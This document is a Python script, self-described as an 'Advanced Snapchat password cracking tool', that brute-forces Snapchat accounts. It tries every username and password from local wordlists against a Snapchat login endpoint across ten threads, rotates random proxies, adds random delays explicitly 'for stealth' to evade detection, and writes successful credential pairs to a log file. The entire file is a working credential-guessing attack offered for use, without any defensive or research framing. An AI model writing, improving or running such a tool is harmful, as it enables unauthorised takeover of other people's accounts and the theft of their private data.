import requests
import time
import random
import concurrent.futures
import pyfiglet

text =pyfiglet.figlet_format("Snap02")
print (text)

# Advanced Snapchat password cracking tool
class SnapchatHacker:
    def __init__(self):
        self.login_url = "https://accounts.snapchat.com/v2/login"
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Safari/537.36",
            "Content-Type": "application/json"
        }
        self.proxies = self.load_proxies("proxies.txt")
        self.username_list = self.load_list("usernames.txt")
        self.password_list = self.load_list("passwords.txt")
        self.success_log = "success_log.txt"
        self.fail_log = "fail_log.txt"

    def load_list(self, filename):
        try:
            with open(filename, "r") as file:
                return [line.strip() for line in file]
        except FileNotFoundError:
            print(f"❌ File not found: {filename}")
            return []

    def load_proxies(self, filename):
         try:
            with open(filename, "r") as file:
                return [line.strip() for line in file]
         except FileNotFoundError:
            print("⚠️ No proxy file found. Using no proxies.")
            return []

    def attempt_login(self, username, password):
        proxy = random.choice(self.proxies) if self.proxies else None
        session = requests.Session()
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}

        payload = {
            "username": username,
            "password": password
        }

        try:
            response = session.post(self.login_url, json=payload, headers=self.headers, timeout=5)
        except requests.exceptions.RequestException as e:
            print(f"❌ Connection error: {e}")
            return

        if response.status_code == 200 and "logged_in_user" in response.text:
            print(f"✅ Success! Found password for {username}: {password}")
            with open(self.success_log, "a") as f:
                f.write(f"{username}:{password}\n")
            return True
        else:
            print(f"❌ Failed for {username} with {password}")
            with open(self.fail_log, "a") as f:
                f.write(f"{username}:{password}\n")
            return False

    def run_attack(self):
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            futures = []
            for username in self.username_list:
                for password in self.password_list:
                    futures.append(executor.submit(self.attempt_login, username, password))
                    time.sleep(random.uniform(0.1, 0.5))  # Random delay for stealth

            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    break

# Start the attack
hacker = SnapchatHacker()
hacker.run_attack()
